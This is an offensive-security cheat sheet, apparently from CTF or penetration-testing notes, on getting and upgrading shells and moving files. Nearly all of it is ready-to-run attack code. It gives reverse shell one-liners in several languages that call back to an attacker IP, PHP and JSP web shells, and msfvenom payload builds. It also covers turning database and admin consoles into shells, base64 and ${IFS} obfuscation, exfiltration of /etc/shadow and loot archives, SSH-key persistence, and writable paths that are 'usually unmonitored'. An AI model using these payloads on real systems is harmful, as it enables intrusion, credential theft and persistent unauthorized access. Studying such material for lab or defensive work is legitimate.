# Shells, TTY upgrade, file transfer

> **What is going on.** A bug gives you *one command*; a reverse shell turns that into a session by making the target connect back to a listener on your machine. That session is a bare pipe, not a terminal, until you upgrade it. File transfer is the same idea in reverse: you serve, the target fetches. Background: [00-concepts.md §3](00-concepts.md#3-shells).

Variables: `$ME` your IP · `$LP` your port. Listener first, always. Ports 443/80/53 pass egress filters most often.

## 1. Listeners

```bash
nc -lvnp $LP                                   # basic
rlwrap -cAr nc -lvnp $LP                       # arrow keys + history (best for Windows shells)
socat -d -d file:`tty`,raw,echo=0 tcp-listen:$LP          # full TTY listener (pair with the socat payload below)
msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/shell_reverse_tcp; set LHOST tun0; set LPORT $LP; run"
```

## 2. Reverse shells

```bash
bash -i >& /dev/tcp/$ME/$LP 0>&1
bash -c 'bash -i >& /dev/tcp/10.10.14.2/443 0>&1'                       # when the injection point is sh, not bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc $ME $LP > /tmp/f  # nc without -e (BusyBox, OpenBSD nc)
nc -e /bin/sh $ME $LP;   busybox nc $ME $LP -e sh
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("10.10.14.2",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("sh")'
php -r '$s=fsockopen("10.10.14.2",443);exec("sh <&3 >&3 2>&3");'
perl -e 'use Socket;$i="10.10.14.2";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("sh -i");'
ruby -rsocket -e 'spawn("sh",[:in,:out,:err]=>TCPSocket.new("10.10.14.2",443))'
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.2:443
curl http://$ME/s.sh | bash                                               # stage a script instead of quoting a payload
echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4yLzQ0MyAwPiYx | base64 -d | bash     # avoids quotes and special chars
```

Bad-character tricks: base64 pipe (above), `${IFS}` for spaces, `{echo,<b64>}|{base64,-d}|{bash,-i}`, URL-encode `&` and `+` in web parameters. More: [Web command-injection sheet](../../Web/01-cheatsheets/ctf-cheatsheets/web/command-injection.md).

**Web shells**

```php
<?php system($_REQUEST['c']); ?>
<?=`$_GET[0]`?>
```

```jsp
<% Runtime.getRuntime().exec(request.getParameter("c")); %>
```

ASPX / full-featured ones: `/usr/share/webshells/` (Kali) or `msfvenom` below.

**Windows**

```powershell
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.2/rev.ps1')"
powershell -e <base64 UTF-16LE>          # make it: echo -n 'IEX(...)' | iconv -t UTF-16LE | base64 -w0
C:\Windows\Temp\nc.exe 10.10.14.2 443 -e cmd.exe
# one-liner TCP shell (put it in rev.ps1 or encode it)
$c=New-Object Net.Sockets.TCPClient('10.10.14.2',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$o=[Text.Encoding]::ASCII.GetBytes($r+'PS '+(pwd).Path+'> ');$s.Write($o,0,$o.Length);$s.Flush()};$c.Close()
```

A ConPTY shell (`Invoke-ConPtyShell`) gives a real interactive Windows terminal; `nc` + `rlwrap` is enough otherwise.

**msfvenom** (`-f` formats: `exe elf war aspx asp jsp hta-psh msi dll psh raw py`)

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$ME LPORT=$LP -f elf -o s.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$ME LPORT=$LP -f exe -o s.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$ME LPORT=$LP -f dll -o s.dll
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$ME LPORT=$LP -f msi -o s.msi        # AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$ME LPORT=$LP -f aspx -o s.aspx
msfvenom -p java/jsp_shell_reverse_tcp   LHOST=$ME LPORT=$LP -f war -o s.war          # Tomcat manager deploy
msfvenom -p php/reverse_php              LHOST=$ME LPORT=$LP -f raw -o s.php
msfvenom -p cmd/unix/reverse_bash        LHOST=$ME LPORT=$LP -f raw
```

`shell_reverse_tcp` (unstaged, one word) works with plain `nc`; `shell/reverse_tcp` (staged) needs `multi/handler`.

**Service consoles → shell**

- Jenkins `/script`: `["bash","-c","bash -i >& /dev/tcp/10.10.14.2/443 0>&1"].execute()` (Windows: `"cmd /c ...".execute()`).
- Tomcat manager: `curl -u tomcat:pass -T s.war "http://$T:8080/manager/text/deploy?path=/s"` → browse `/s/`.
- MSSQL: `EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami';`
- MySQL (FILE priv): `SELECT '<?php system($_GET[0]);?>' INTO OUTFILE '/var/www/html/s.php';`
- PostgreSQL superuser: `COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/10.10.14.2/443 0>&1"';`
- Redis no-auth: `CONFIG SET dir /var/www/html` · `CONFIG SET dbfilename s.php` · `SET x "<?php system($_GET[0]);?>"` · `SAVE`.
- WordPress admin: Theme editor `404.php` / upload a plugin zip. phpMyAdmin: `INTO OUTFILE`. Grafana/Gitea/others: search `<app> authenticated RCE`.

## 3. TTY upgrade (do it before anything interactive)

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'      # or: script -qc /bin/bash /dev/null
# press Ctrl+Z
stty raw -echo; fg
# press Enter twice, then inside the shell:
export TERM=xterm-256color SHELL=/bin/bash;  stty rows 50 cols 200       # your size: `stty size` in a local terminal
```

In **fish** the middle line is `stty raw -echo; fg` as well, but run your listener from `bash` to avoid job-control surprises.
Better persistence: add your key to `~/.ssh/authorized_keys` and SSH in (`ssh-keygen -t ed25519 -f k -N ''`).

## 4. File transfer

**Serve from your machine**

```bash
python3 -m http.server 80 -d www                 # HTTP
impacket-smbserver s . -smb2support -username u -password p        # SMB (Windows: net use \\ME\s /user:u p)
python3 -m pyftpdlib -p 21 -w                    # FTP with write
nc -lvnp 9001 > loot.bin                         # raw receive
```

Upload receiver: [Web/scripts/exfil_server.py](../../Web/scripts/exfil_server.py) logs any POST body.

**Linux target**

```bash
wget http://$ME/f -O /tmp/f;   curl http://$ME/f -o /tmp/f;   curl http://$ME/lp.sh | sh
exec 3<>/dev/tcp/$ME/80; printf 'GET /f HTTP/1.0\r\n\r\n' >&3; cat <&3 > /tmp/f      # pure bash (strip the headers)
scp f user@$T:/tmp/;   scp user@$T:/etc/passwd .
nc $ME 9001 < /etc/shadow;   cat f > /dev/tcp/$ME/9001          # exfil
curl -F 'f=@/etc/passwd' http://$ME/;   curl --data-binary @file http://$ME/
base64 -w0 f      # copy-paste → `base64 -d > f` on the other side;  verify with md5sum
```

**Windows target**

```powershell
iwr http://10.10.14.2/f.exe -OutFile C:\Windows\Temp\f.exe          # Invoke-WebRequest
(New-Object Net.WebClient).DownloadFile('http://10.10.14.2/f.exe','C:\Windows\Temp\f.exe')
certutil -urlcache -split -f http://10.10.14.2/f.exe C:\Windows\Temp\f.exe
curl.exe http://10.10.14.2/f.exe -o f.exe;   bitsadmin /transfer j http://10.10.14.2/f.exe C:\Windows\Temp\f.exe
copy \\10.10.14.2\s\f.exe .;   copy loot.zip \\10.10.14.2\s\                  # SMB both ways
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\f'))                       # exfil by copy-paste
(New-Object Net.WebClient).UploadFile('http://10.10.14.2/', 'C:\loot.zip')
```

`evil-winrm`: `upload local remote` / `download remote local`. Writable, usually unmonitored paths:
`C:\Windows\Temp`, `C:\Users\Public`, `C:\ProgramData`, `C:\Windows\Tasks`, `C:\Windows\System32\spool\drivers\color` (AppLocker default-allowed).
Linux: `/tmp`, `/dev/shm`, `/var/tmp` (check `mount | grep noexec`).
